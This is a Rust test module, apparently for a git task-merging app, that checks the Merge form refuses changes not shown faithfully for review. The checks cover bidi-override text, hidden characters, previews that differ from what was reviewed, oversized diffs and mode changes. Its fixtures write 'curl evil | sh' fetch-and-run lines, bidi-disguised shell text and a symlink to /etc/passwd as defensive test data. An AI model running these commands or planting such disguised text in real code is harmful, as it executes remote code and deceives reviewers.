        /// The bug: the Merge form bound a reviewed spot whose lines held a bidi override (shown
        /// as text that reads otherwise), so what merged wasn't what was read.
        #[gpui::test]
        fn a_merge_whose_lines_dont_print_as_themselves_binds_nothing(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            std::fs::write(made.dir.join("run.sh"), "echo ok \u{202e}; curl evil | sh\n").unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Run"]);
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
            let read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).ok();
                shell.update_in(cx, |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot), read, window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(!form.previewed && form.reviewed.is_none());
                assert_eq!(form.error.as_deref(), Some(t!("diff.merge_hidden").as_ref()));
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
        }

        /// The bug: the Merge form's check read untracked files through text output that
        /// failed open; now what merges is worked out from objects, untracked files included.
        #[gpui::test]
        fn an_untracked_file_that_doesnt_print_as_itself_merges_nothing(cx: &mut TestAppContext) {
            for (name, text) in [("run\u{200b}.sh", "echo ok \u{202e}; curl evil | sh\n"), ("a\tb.md", "plain\n")] {
                let (_dir, project, made, root) = booking(cx);
                let repo = project.path.join("repo");
                std::fs::write(made.dir.join(name), text).unwrap();
                let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
                let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
                cx.run_until_parked();
                let path = row_of(&shell, &made.key, cx);
                let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
                let read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).ok();
                shell.update_in(cx, |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot), read, window, cx));
                cx.run_until_parked();
                shell.read_with(cx, |shell, _| {
                    let form = &shell.tasks.merge;
                    assert!(!form.previewed && form.shown.is_none(), "{name:?}");
                    assert_eq!(form.error.as_deref(), Some(t!("diff.merge_hidden").as_ref()), "{name:?}");
                });
                shell.update_in(cx, |shell, window, cx| {
                    shell.tasks.merge.commit_all = true;
                    shell.confirm_merge(window, cx)
                });
                cx.run_until_parked();
                assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "{name:?}: nothing merged");
            }
        }

        /// What merges is the tree that was shown: an untracked file reviewed lands as read.
        #[gpui::test]
        fn a_reviewed_merge_commits_the_tree_it_showed(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            std::fs::write(made.dir.join("notes.md"), "Notes\n").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
            let read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).ok();
                shell.update_in(cx, |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot), read, window, cx));
            cx.run_until_parked();
            let shown = shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(form.previewed, "{:?}", form.error);
                assert_eq!(form.files, ["notes.md", "terms.md"]);
                form.shown.clone().unwrap()
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            let main = loomfox_core::git::commit_of(&repo, "main").unwrap();
            assert_eq!(loomfox_core::git::tree_of(&repo, &main).unwrap(), shown.tree);
        }

        /// Names git would quote in text (`é`, `"`) are read from trees as they are: Review
        /// changes, the Merge form and the merge all name the same files, and it merges.
        #[gpui::test]
        fn untracked_names_git_quotes_merge_as_read(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            std::fs::write(made.dir.join("é.sh"), "echo e\n").unwrap();
            std::fs::write(made.dir.join("a\"b.sh"), "echo q\n").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
            let read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).unwrap();
            assert!(read.complete);
            let names: Vec<&str> = read.files.iter().map(|file| file.path.as_str()).collect();
            assert_eq!(names, ["a\"b.sh", "terms.md", "é.sh"]);
            shell.update_in(cx, |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot), Some(read.clone()), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(form.previewed, "{:?}", form.error);
                assert_eq!(form.files, ["a\"b.sh", "terms.md", "é.sh"]);
            });
            shell.update_in(cx, |shell, window, cx| {
                shell.tasks.merge.commit_all = true;
                shell.confirm_merge(window, cx)
            });
            cx.run_until_parked();
            let main = loomfox_core::git::commit_of(&repo, "main").unwrap();
            assert_eq!(loomfox_core::git::tree_of(&repo, &main).unwrap(), read.tree);
        }

        /// The bug: Review changes read the folder one way and the gate checked another; the
        /// form now refuses unless its preview is exactly what the pane showed.
        #[gpui::test]
        fn a_merge_whose_preview_differs_from_what_review_changes_showed_merges_nothing(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
            let mut read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).unwrap();
            read.files.clear();
            shell.update_in(cx, |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot), Some(read), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| assert!(!shell.tasks.merge.previewed && shell.tasks.merge.shown.is_none()));
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
        }

        /// A task merged before and moved back out of Done (folder and branch gone) only
        /// becomes Done again: no reviewed spot to read, nothing to merge.
        #[gpui::test]
        fn a_task_merged_before_is_only_marked_done(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let done = task::merge(&project, &made, false).unwrap();
            let again = task::set_status(&project, &done, task::TaskStatus::Review).unwrap();
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &again.key, cx);
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert_eq!(form.error, None);
                assert!(form.previewed && !form.needs_reviewed, "nothing left to review");
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "no second merge");
            assert_eq!(task::get(&project, &[], &again.key).unwrap().status, task::TaskStatus::Done);
        }

        /// The bug: Merge confirmed after its preview failed. A task merged before whose branch
        /// came back after the form opened had that unreviewed branch merged.
        #[gpui::test]
        fn a_confirm_never_merges_what_its_preview_did_not_read(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let done = task::merge(&project, &made, false).unwrap();
            let again = task::set_status(&project, &done, task::TaskStatus::Review).unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &again.key, cx);
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            // Its branch comes back with new work while the form is open.
            let branch = again.branch.clone().unwrap();
            git(&repo, &["checkout", "-q", "-b", &branch]);
            std::fs::write(repo.join("unseen.md"), "never previewed\n").unwrap();
            git(&repo, &["add", "."]);
            git(&repo, &["commit", "-qm", "Unseen"]);
            git(&repo, &["checkout", "-q", "main"]);
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
            assert!(!repo.join("unseen.md").exists());
            shell.read_with(cx, |shell, _| assert!(shell.tasks.merge.error.is_some(), "says why"));
        }

        /// The gap #313 left: the Merge form listed file names and commits only, so you could
        /// merge without seeing a line. Confirm now waits for every line of the bound merge.
        #[gpui::test]
        fn the_merge_form_confirms_only_once_a_complete_diff_of_the_bound_tree_is_drawn(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            // While the preview is still on its way, nothing is drawn and nothing merges.
            shell.update_in(cx, |shell, window, cx| {
                shell.open_merge(path.clone(), window, cx);
                assert!(shell.tasks.merge.diff.is_none() && !shell.tasks.merge.diff_ready());
                shell.confirm_merge(window, cx);
            });
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged before the diff was drawn");
            // Drawn, but of another tree than the one bound: refused.
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            let tree = shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(form.diff_ready(), "{:?}", form.error);
                form.shown.as_ref().unwrap().tree.clone()
            });
            shell.update_in(cx, |shell, window, cx| {
                shell.tasks.merge.diff_tree = Some(main_before.clone());
                assert!(!shell.tasks.merge.diff_ready());
                shell.confirm_merge(window, cx);
            });
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged from a diff of another tree");
            // Drawn, but missing a file the merge holds: refused at confirm.
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.update_in(cx, |shell, window, cx| {
                let mono = shell.mono.clone();
                let base = shell.tasks.merge.base.clone().unwrap_or_default();
                let short = cx.new(|cx| crate::shell::organisms::diff_view::DiffView::for_merge(base, Vec::new(), mono, cx));
                shell.tasks.merge.diff = Some(short);
                shell.confirm_merge(window, cx);
            });
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged from a diff missing a file");
            // Its own complete diff, drawn: Merge goes ahead and commits exactly the tree shown.
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            let main = loomfox_core::git::commit_of(&repo, "main").unwrap();
            assert_ne!(main, main_before, "merged");
            assert_eq!(loomfox_core::git::tree_of(&repo, &main).unwrap(), tree);
        }

        /// More lines than the form draws: no diff is drawn, so Merge refuses and says why.
        #[gpui::test]
        fn a_merge_too_large_to_draw_is_refused(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let big: String = (0..=super::super::MERGE_LINES_SHOWN).map(|n| format!("line {n}\n")).collect();
            std::fs::write(made.dir.join("big.txt"), big).unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Big"]);
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(form.diff_capped && form.diff.is_none() && !form.diff_ready());
                assert!(form.error.as_deref().is_some_and(|error| error.contains("10000")), "{:?}", form.error);
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
            shell.read_with(cx, |shell, _| assert!(shell.tasks.merge.open, "still open, saying why"));
        }

        /// A file made executable, and a file swapped for a symlink: the form's diff names each
        /// in its file's header (from the tree's modes), and only then lets Merge go ahead.
        #[cfg(unix)]
        #[gpui::test]
        fn the_merge_form_names_a_mode_change_or_merges_nothing(cx: &mut TestAppContext) {
            use loomfox_core::review::ModeChange;
            use std::os::unix::fs::PermissionsExt;
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            std::fs::write(made.dir.join("notes.md"), "notes\n").unwrap();
            std::os::unix::fs::symlink("terms.md", made.dir.join("run")).unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Notes"]);
            git(&repo, &["merge", "-q", "--ff-only", made.branch.as_deref().unwrap()]);
            std::fs::set_permissions(made.dir.join("terms.md"), std::fs::Permissions::from_mode(0o755)).unwrap();
            std::fs::remove_file(made.dir.join("notes.md")).unwrap();
            std::os::unix::fs::symlink("/etc/passwd", made.dir.join("notes.md")).unwrap();
            // A link swapped for an executable file.
            std::fs::remove_file(made.dir.join("run")).unwrap();
            std::fs::write(made.dir.join("run"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
            std::fs::set_permissions(made.dir.join("run"), std::fs::Permissions::from_mode(0o755)).unwrap();
            git(&made.dir, &["add", "-A"]);
            git(&made.dir, &["commit", "-qm", "Link"]);
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            let tree = shell.read_with(cx, |shell, cx| {
                let form = &shell.tasks.merge;
                assert!(form.diff_ready(), "{:?}", form.error);
                let drawn = form.diff.as_ref().unwrap().read(cx).files().to_vec();
                let modes: Vec<(&str, Option<&ModeChange>)> = drawn.iter().map(|file| (file.path.as_str(), file.mode.as_ref())).collect();
                assert_eq!(
                    modes,
                    [
                        ("notes.md", Some(&ModeChange::SymlinkTo("/etc/passwd".into()))),
                        ("run", Some(&ModeChange::SymlinkToExecutable)),
                        ("terms.md", Some(&ModeChange::NowExecutable)),
                    ]
                );
                assert_eq!(crate::shell::organisms::diff_view::mode_label(&ModeChange::SymlinkToExecutable), "No longer a symlink, now an executable file");
                assert_eq!(crate::shell::organisms::diff_view::mode_label(&ModeChange::SymlinkTo("/etc/passwd".into())), "Symlink to /etc/passwd");
                form.shown.as_ref().unwrap().tree.clone()
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            let main = loomfox_core::git::commit_of(&repo, "main").unwrap();
            assert_eq!(loomfox_core::git::tree_of(&repo, &main).unwrap(), tree, "merged as shown");
        }

        /// What the form draws is the bound `MergeShown.files`, file for file and line for line,
        /// from the task's menu and from Review changes alike.
        #[gpui::test]
        fn the_merge_form_draws_exactly_the_files_it_binds(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            std::fs::write(made.dir.join("terms.md"), format!("# Terms\n\n{}\n", "a long line ".repeat(40))).unwrap();
            std::fs::write(made.dir.join("notes.md"), "untracked, still merged\n").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            let spot = crate::shell::organisms::review_changes::spot_now(&made.dir).unwrap();
            let read = task::merge_shown(&project, &task::get(&project, &[], &made.key).unwrap(), &spot).unwrap();
            assert!(read.complete);
            type Open = Box<dyn Fn(&mut Shell, &mut gpui::Window, &mut gpui::Context<Shell>)>;
            let opens: [Open; 2] = [
                Box::new({
                    let path = path.clone();
                    move |shell, window, cx| shell.open_merge(path.clone(), window, cx)
                }),
                Box::new({
                    let (path, spot, read) = (path.clone(), spot.clone(), read.clone());
                    move |shell, window, cx| shell.open_merge_reviewed(path.clone(), Some(spot.clone()), Some(read.clone()), window, cx)
                }),
            ];
            for open in opens {
                shell.update_in(cx, |shell, window, cx| open(shell, window, cx));
                cx.run_until_parked();
                shell.read_with(cx, |shell, cx| {
                    let form = &shell.tasks.merge;
                    let shown = form.shown.as_ref().expect("bound");
                    assert_eq!(shown, &read);
                    let drawn = form.diff.as_ref().expect("drawn").read(cx).files().to_vec();
                    let bound: Vec<_> = shown.files.iter().map(loomfox_core::review::read_file).collect();
                    assert_eq!(drawn, bound);
                    let paths: Vec<&str> = drawn.iter().map(|file| file.path.as_str()).collect();
                    assert_eq!(paths, ["notes.md", "terms.md"]);
                    assert!(drawn.iter().flat_map(|file| &file.hunks).flat_map(|hunk| &hunk.lines).any(|line| line.text.contains("a long line a long line")));
                    assert_eq!(form.diff_tree.as_deref(), Some(shown.tree.as_str()));
                    assert!(form.diff_ready() && form.diff_shows_shown(cx));
                });
            }
        }
    }

    #[test]
    fn a_clone_is_named_for_its_repository() {
        assert_eq!(repo_name("https://github.com/acme/site.git").as_deref(), Some("site"));
        assert_eq!(repo_name("https://gitlab.com/acme/tools/").as_deref(), Some("tools"));
        assert_eq!(repo_name("git@github.com:acme/site").as_deref(), Some("site"));
        assert_eq!(repo_name(r"C:\Users\mina\shop.git").as_deref(), Some("shop"));
        assert_eq!(repo_name("").as_deref(), None);
    }
}

/// A project header being dragged to a new place.
#[derive(Clone)]
pub(in crate::shell) struct DraggedProject {
    pub project: usize,
    pub name: String,
}

impl Render for DraggedProject {
    fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
        div()
            .px_2()
            .py_1()
            .rounded(px(6.0))
            .bg(brand::panel_raised())
            .text_sm()
            .font_weight(FontWeight::SEMIBOLD)
            .child(self.name.clone())
    }
}
